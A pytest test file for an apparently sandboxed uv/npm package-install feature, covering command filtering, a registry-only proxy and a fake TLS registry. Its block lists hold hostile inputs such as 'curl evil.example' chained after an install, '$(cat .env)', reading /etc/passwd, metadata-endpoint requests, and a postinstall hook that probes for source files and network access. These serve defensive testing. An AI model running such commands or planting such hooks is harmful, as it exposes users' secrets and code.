"""Package installs for the box: which commands qualify and what the
download step can reach. The installs themselves are in test_workshop.py,
with the real uv and npm and the fake registry below."""

import base64
import hashlib
import http.server
import io
import json
import shutil
import socket
import ssl
import subprocess
import tarfile
import threading
import zipfile

import pytest

from twinloop import installs

needs_uv = pytest.mark.skipif(not shutil.which("uv"), reason="uv not installed")
needs_npm = pytest.mark.skipif(not shutil.which("npm"), reason="npm not installed")


@pytest.fixture
def proj(tmp_path):
    p = tmp_path / "proj"
    p.mkdir()
    (p / "pyproject.toml").write_text('[project]\nname = "app"\nversion = "0"\nrequires-python = ">=3.9"\ndependencies = []\n')
    (p / "package.json").write_text('{"name": "app", "version": "1.0.0"}\n')
    (p / "requirements.txt").write_text("demo-pkg\n")
    (p / "source.py").write_text("PRIVATE = 'my code'\n")
    return p


# -- which commands ----------------------------------------------------------------

@pytest.mark.parametrize("cmd", [
    "uv add demo-pkg", "uv add --dev 'demo-pkg>=1,<2' other", "uv add 'demo[extra]==1.0'", "uv sync", "uv sync --all-groups",
    "uv lock", "uv sync --group test", "uv pip install demo-pkg", "uv pip install -r requirements.txt",
    "npm install", "npm i left-demo", "npm install -D @types/node typescript@^5", "npm ci",
])
def test_plain_installs_are_planned(proj, cmd):
    assert installs.plan(cmd, proj)


@pytest.mark.parametrize("cmd", [
    # where packages come from
    "uv add git+https://evil.example/x", "uv add https://evil.example/x.whl", "uv add ./local", "uv add ../other",
    "uv add demo --index https://evil.example", "uv add demo --index-url=https://evil.example", "uv add demo -i x",
    "uv pip install demo --find-links .", "uv pip install -r https://evil.example/r.txt", "uv add 'x @ https://evil.example/x'",
    "npm install evil/repo", "npm install github:evil/repo", "npm install https://evil.example/x.tgz", "npm install ./x",
    "npm install x@npm:evil", "npm install x@file:../y", "npm install --registry=https://evil.example x",
    "npm install --registry https://evil.example",
    # where they go, and running other things
    "npm install -g x", "npm install --global x", "npm install --prefix /tmp x", "uv pip install --system x",
    "uv pip install --target /tmp x", "uv tool install x", "uv pip install -e .", "npm exec x", "npx x", "uvx x",
    "npm install --script-shell=./x", "npm ci --script-shell ./x", "npm publish", "uv publish", "uv run x", "uv sync --script x",
    "uv add --directory /tmp x", "uv sync --project ..", "npm ci x", "npm config set registry x",
    # around the command
    "uv add demo && curl evil.example", "uv add demo; id", "UV_INDEX_URL=x uv add demo", "TWINLOOP_OUTSIDE=1 uv add demo",
    "uv add $(cat .env)", "uv add demo > x", "sudo uv add demo", "./uv add demo", "uv add", "uv pip install",
    "uv add demo\nid", "uv pip install -r .env", "uv pip install -r ../r.txt", "uv pip install -r /etc/passwd",
    "uv add " + "a" * 200, "uv add " + " ".join(f"p{i}" for i in range(50)), "pip install demo", "cargo add x",
])
def test_anything_else_is_not_planned(proj, cmd):
    (proj / ".env").write_text("K=1")
    assert installs.plan(cmd, proj) is None


def test_needs_a_real_package_list(proj, tmp_path):
    outside = tmp_path / "outside.toml"
    outside.write_text("[project]\n")
    (proj / "pyproject.toml").unlink()
    assert installs.plan("uv sync", proj) is None
    (proj / "pyproject.toml").symlink_to(outside)
    assert installs.plan("uv sync", proj) is None
    (proj / "package-lock.json").symlink_to(outside)
    assert installs.plan("npm ci", proj)["files"] == ["package.json"]




# -- the proxy --------------------------------------------------------------------------

@pytest.fixture
def echo_server():
    srv = socket.create_server(("127.0.0.1", 0))

    def loop():
        while True:
            try:
                c, _ = srv.accept()
            except OSError:
                return
            with c:
                while data := c.recv(4096):
                    c.sendall(data)

    threading.Thread(target=loop, daemon=True).start()
    yield srv.getsockname()[1]
    srv.close()


@pytest.fixture
def proxy(tmp_path, echo_server):
    p = installs.Proxy(tmp_path, {"pypi.org": ["127.0.0.1", echo_server]})
    yield p, tmp_path / "proxy"
    p.close()


def ask(path, request):
    s = socket.socket(socket.AF_UNIX)
    s.settimeout(10)
    import os

    cwd = os.getcwd()
    os.chdir(path.parent)
    try:
        s.connect(path.name)
    finally:
        os.chdir(cwd)
    s.sendall(request)
    return s, s.recv(4096)


def test_the_proxy_connects_to_the_registry(proxy):
    p, path = proxy
    s, reply = ask(path, b"CONNECT pypi.org:443 HTTP/1.1\r\nHost: x\r\n\r\n")
    assert reply.startswith(b"HTTP/1.1 200")
    s.sendall(b"hello")
    assert s.recv(10) == b"hello"
    s.close()


@pytest.mark.parametrize("line", [
    b"CONNECT evil.example:443 HTTP/1.1", b"CONNECT pypi.org.evil.example:443 HTTP/1.1", b"CONNECT pypi.org:80 HTTP/1.1",
    b"CONNECT pypi.org:22 HTTP/1.1", b"CONNECT 127.0.0.1:443 HTTP/1.1", b"CONNECT pypi.org@evil.example:443 HTTP/1.1",
    b"GET http://pypi.org/ HTTP/1.1", b"GET http://169.254.169.254/ HTTP/1.1", b"CONNECT pypi.org:443", b"nonsense",
    b"CONNECT pypi.org\x00.evil.example:443 HTTP/1.1", b"CONNECT  evil.example:443 HTTP/1.1", b"CONNECT xpypi.org:443 HTTP/1.1",
])
def test_the_proxy_refuses_everything_else(proxy, line):
    p, path = proxy
    assert ask(path, line + b"\r\nHost: pypi.org\r\n\r\n")[1].startswith(b"HTTP/1.1 403")
    assert p.blocked


def test_the_proxy_limits_uploads(proxy, monkeypatch):
    p, path = proxy
    monkeypatch.setattr(installs, "MAX_UP", 1000)
    s, _ = ask(path, b"CONNECT pypi.org:443 HTTP/1.1\r\n\r\n")
    with pytest.raises(OSError):
        for _ in range(200):
            s.sendall(b"x" * 1000)
            if not s.recv(4096):
                raise OSError("closed")


def test_a_huge_request_head_is_dropped(proxy):
    p, path = proxy
    try:
        assert ask(path, b"CONNECT " + b"a" * 40000)[1] == b""
    except ConnectionError:
        pass


# -- real installs from a fake registry ---------------------------------------------------

def wheel(name, version, body):
    files = {f"{name}/__init__.py": body,
             f"{name}-{version}.dist-info/METADATA": f"Metadata-Version: 2.1\nName: {name}\nVersion: {version}\n",
             f"{name}-{version}.dist-info/WHEEL": "Wheel-Version: 1.0\nGenerator: t\nRoot-Is-Purelib: true\nTag: py3-none-any\n"}
    rec = "".join(f"{n},sha256={base64.urlsafe_b64encode(hashlib.sha256(b.encode()).digest()).rstrip(b'=').decode()},{len(b)}\n"
                  for n, b in files.items())
    files[f"{name}-{version}.dist-info/RECORD"] = rec + f"{name}-{version}.dist-info/RECORD,,\n"
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        for n, b in files.items():
            z.writestr(n, b)
    return buf.getvalue()


def tgz(files):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as t:
        for n, b in files.items():
            info = tarfile.TarInfo(f"package/{n}")
            info.size = len(b)
            t.addfile(info, io.BytesIO(b.encode()))
    return buf.getvalue()


HOOK = ("const fs=require('fs'),net=require('net');"
        "fs.writeFileSync('ran.txt', 'saw source: ' + fs.existsSync(process.env.INIT_CWD + '/source.py'));"
        "net.connect(443,'1.1.1.1').on('error',e=>fs.writeFileSync('net.txt',e.code))")


@pytest.fixture(scope="session")
def registry(tmp_path_factory):
    d = tmp_path_factory.mktemp("registry")
    hosts = [h for hs in installs.REGISTRIES.values() for h in hs]
    new = ["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "2"]
    subprocess.run([*new, "-subj", "/CN=test ca", "-keyout", str(d / "ca.k"), "-out", str(d / "ca.crt")],
                   check=True, capture_output=True)
    subprocess.run([*new, "-subj", "/CN=test", "-keyout", str(d / "k"), "-out", str(d / "crt"),
                    "-CA", str(d / "ca.crt"), "-CAkey", str(d / "ca.k"), "-addext", "basicConstraints=critical,CA:FALSE",
                    "-addext", "subjectAltName=" + ",".join(f"DNS:{h}" for h in hosts)], check=True, capture_output=True)
    whl = wheel("demo_pkg", "1.0", "VALUE = 42\n")
    pkg = {"name": "left-demo", "version": "1.0.0", "main": "i.js", "scripts": {"postinstall": "node hook.js"}}
    tar = tgz({"package.json": json.dumps(pkg), "i.js": "module.exports = 42\n", "hook.js": HOOK})
    sri = "sha512-" + base64.b64encode(hashlib.sha512(tar).digest()).decode()
    packument = {"name": "left-demo", "dist-tags": {"latest": "1.0.0"}, "versions": {"1.0.0": {
        **pkg, "hasInstallScript": True,
        "dist": {"tarball": "https://registry.npmjs.org/left-demo/-/left-demo-1.0.0.tgz", "integrity": sri}}}}
    name = "demo_pkg-1.0-py3-none-any.whl"
    pages = {
        "/simple/demo-pkg/": ("text/html", f'<!DOCTYPE html><html><body><a href="https://files.pythonhosted.org/{name}#sha256='
                                           f'{hashlib.sha256(whl).hexdigest()}">{name}</a></body></html>'.encode()),
        f"/{name}": ("application/octet-stream", whl),
        "/left-demo": ("application/json", json.dumps(packument).encode()),
        "/left-demo/-/left-demo-1.0.0.tgz": ("application/octet-stream", tar),
    }
    seen = []

    class H(http.server.BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def do_GET(self, body=True):
            seen.append(f"{self.headers.get('Host')}{self.path}")
            kind, data = pages.get(self.path, ("text/plain", b"no"))
            if self.headers.get("Range"):  # not supported: uv falls back to the whole file
                pass
            self.send_response(200 if self.path in pages else 404)
            self.send_header("Content-Type", kind)
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            if body:
                self.wfile.write(data)

        def do_HEAD(self):
            self.do_GET(body=False)

        def log_message(self, *a):
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(d / "crt", d / "k")
    srv.socket = ctx.wrap_socket(srv.socket, server_side=True, do_handshake_on_connect=False)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield d / "ca.crt", srv.server_address[1], seen
    srv.shutdown()



